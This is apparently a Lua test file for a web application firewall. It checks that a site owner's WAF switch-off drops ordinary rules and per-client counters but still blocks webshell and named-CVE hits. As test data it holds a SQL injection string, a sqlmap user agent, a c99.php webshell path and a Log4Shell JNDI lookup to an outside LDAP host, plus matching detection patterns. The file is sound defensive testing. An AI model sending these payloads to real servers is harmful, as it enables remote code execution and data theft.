-- A site owner's WAF switch keeps the CVE and webshell rules on.
-- Run via `make test-lua`.
--
-- A scoped (cPanel) token may switch the WAF off for its own site: a
-- whole-WAF host exclude. Since 2026-11-26 the daemon marks that entry
-- keep_critical, and the edge then runs the WAF and keeps only the hits of
-- cfm_waf.WAF_TENANT_KEPT_REASONS (named CVEs, webshells): an owner can stop
-- false positives on its site, not open it to a known exploit. The operator's
-- own whole-WAF exclude still switches everything off.
--
-- cfm-edge says which site it is (cfm_waf_excluded.lua; its excludes.rs). Here: cfm_waf.check with
-- ctx.critical_only: ordinary rules record nothing (the deferred 201 / 511 blocks included), the kept
-- families still block.

_G.ngx = {
  now           = function() return 1000 end,
  time          = function() return 1000 end,
  decode_base64 = function(_) return nil end,
  log           = function(_, _) end,
  ERR           = 0, WARN = 1, INFO = 2,
}
package.path = "configs/lua/?.lua;" .. package.path
local waf = require("cfm_waf")

local fails = 0
local function check(cond, msg)
  if cond then return end
  fails = fails + 1
  io.stderr:write("FAIL: " .. msg .. "\n")
end

-- ── cfm_waf.check under critical_only ──────────────────────────────────────
do
  local function run(t, critical)
    local hit, reason, _, action, hits, rule_id = waf.check({
      critical_only = critical or nil,
      uri = t.uri or "/index.php", args = t.args or "",
      raw_uri = (t.uri or "/index.php") .. "?" .. (t.args or ""),
      method = t.method or "GET", ip = "203.0.113.5", body = t.body or "",
      headers = { ["user-agent"] = t.ua or "Mozilla/5.0", accept = "*/*", ["content-type"] = t.ct },
    })
    return { hit = hit, reason = tostring(reason), action = action, rule_id = rule_id, n = #(hits or {}) }
  end
  local function show(r) return r.reason .. "/" .. tostring(r.action) .. " id=" .. tostring(r.rule_id) .. " hits=" .. r.n end

  local sqli   = { args = "id=1%27%20UNION%20SELECT%201,2,3--%20-" }
  local sqlmap = { ua = "sqlmap/1.8.2#stable (https://sqlmap.org)" }
  local shell  = { uri = "/wp-content/uploads/c99.php" }
  dofile("scripts/tests/waf_engine_stub.lua").says(function(e)
    local out = {}
    if e.uri == shell.uri then out[1] = { 413, "PATH:c99.php" } end
    if e.headers["user-agent"] == sqlmap.ua then out[#out + 1] = { 201, "UA_SQLMAP", "block" } end
    if e.query:find("UNION%20SELECT", 1, true) then out[#out + 1] = { 301, "SQLI" } end
    if e.query:find("${jndi:", 1, true) then out[#out + 1] = { 328, "JNDI" } end
    return out
  end)
  local log4j  = { args = "q=${jndi:ldap://198.51.100.9/a}" }

  -- The rules are armed as shipped: each of these is a hit with the WAF on.
  local r = run(sqli);   check(r.hit and r.action == "block", "WAF on: SQLi blocks (" .. show(r) .. ")")
  r = run(sqlmap);       check(r.hit and r.rule_id == 201, "WAF on: sqlmap is rule 201 (" .. show(r) .. ")")
  r = run(shell);        check(r.hit and r.reason:find("^WAF_WEBSHELL") and r.action == "block", "WAF on: c99.php blocks (" .. show(r) .. ")")
  -- (With the WAF on, the same request also trips an RCE block, which owns the headline.)
  r = run(log4j);        check(r.hit, "WAF on: log4shell is a hit (" .. show(r) .. ")")

  -- Switched off by the owner: ordinary rules record nothing at all.
  r = run(sqli, true);   check(not r.hit and r.n == 0, "owner switch: SQLi records nothing (" .. show(r) .. ")")
  r = run(sqlmap, true); check(not r.hit and r.n == 0, "owner switch: the deferred 201 block is dropped (" .. show(r) .. ")")
  r = run({ ua = sqlmap.ua, args = sqli.args }, true)
  check(not r.hit and r.n == 0, "owner switch: sqlmap + SQLi records nothing (" .. show(r) .. ")")
  -- The kept families are untouched.
  r = run(shell, true)
  check(r.hit and r.reason == "WAF_WEBSHELL:PATH:c99.php" and r.action == "block" and r.rule_id == 413,
        "owner switch: the webshell rule still blocks (" .. show(r) .. ")")
  r = run(log4j, true)
  check(r.hit and r.reason:find("^WAF_CVE") and r.rule_id == 328 and r.n == 1, "owner switch: the CVE rule still fires, alone (" .. show(r) .. ")")
  -- A kept hit is the headline even with an ordinary payload on the same request.
  r = run({ uri = shell.uri, args = sqli.args, ua = sqlmap.ua }, true)
  check(r.hit and r.reason:find("^WAF_WEBSHELL") and r.n == 1, "owner switch: only the kept hit is recorded (" .. show(r) .. ")")
end

-- ── the counting rules do not count on a switched-off site ───────────────
-- Their counters are per client, not per site: counted on the switched-off
-- site, the client's first XML-RPC call or login on ANOTHER site was blocked
-- or challenged for requests this site had dropped.
do
  local engine = dofile("scripts/tests/waf_engine_stub.lua")
  engine.says(function(q)
    return { q.uri == "/xmlrpc.php" and { 512, "AUTH_WP_XMLRPC_POST_BURST" } or q.uri == "/wp-login.php" and { 501, "AUTH_WP_LOGIN" } or nil }
  end)
  local function run(host, critical, t)
    local hit, reason = waf.check({
      critical_only = critical or nil, host = host, peer = t.peer,
      uri = t.uri, args = "", raw_uri = t.uri, method = "POST", ip = "203.0.113.5", body = t.body,
      headers = { ["user-agent"] = "Mozilla/5.0", accept = "*/*", ["content-type"] = t.ct, host = host } })
    return hit, tostring(reason)
  end
  local xml = { uri = "/xmlrpc.php", ct = "text/xml",
    body = "<?xml version='1.0'?><methodCall><methodName>wp.getPosts</methodName><params></params></methodCall>" }
  local login = { uri = "/wp-login.php", ct = "application/x-www-form-urlencoded",
    body = "log=admin&pwd=secret&wp-submit=Log+In", peer = "198.51.100.1" }
  for name, req in pairs({ xmlrpc = xml, login = login }) do
    -- The rule is live: enough of these with the WAF on is a hit.
    engine.forget()
    local fired = false
    for _ = 1, 40 do if run("on.gr", nil, req) then fired = true; break end end
    check(fired, name .. ": the counting rule fires with the WAF on (the test would prove nothing otherwise)")
    -- Switched off: nothing is counted, and the next site starts clean.
    engine.forget()
    for _ = 1, 40 do
      local hit, reason = run("off.gr", true, req)
      check(not hit, name .. ": a hit on the switched-off site (" .. reason .. ")")
    end
    check(engine.counted() == 0, name .. ": the switched-off site moved a counter")
    local hit, reason = run("victim.gr", nil, req)
    check(not hit, name .. ": the client's first request on another site is a hit (" .. reason .. ")")
  end
end

if fails > 0 then
  io.stderr:write(("cfm_waf_tenant_switch_test: %d failure(s)\n"):format(fails))
  os.exit(1)
end
print("cfm_waf_tenant_switch_test: ok")
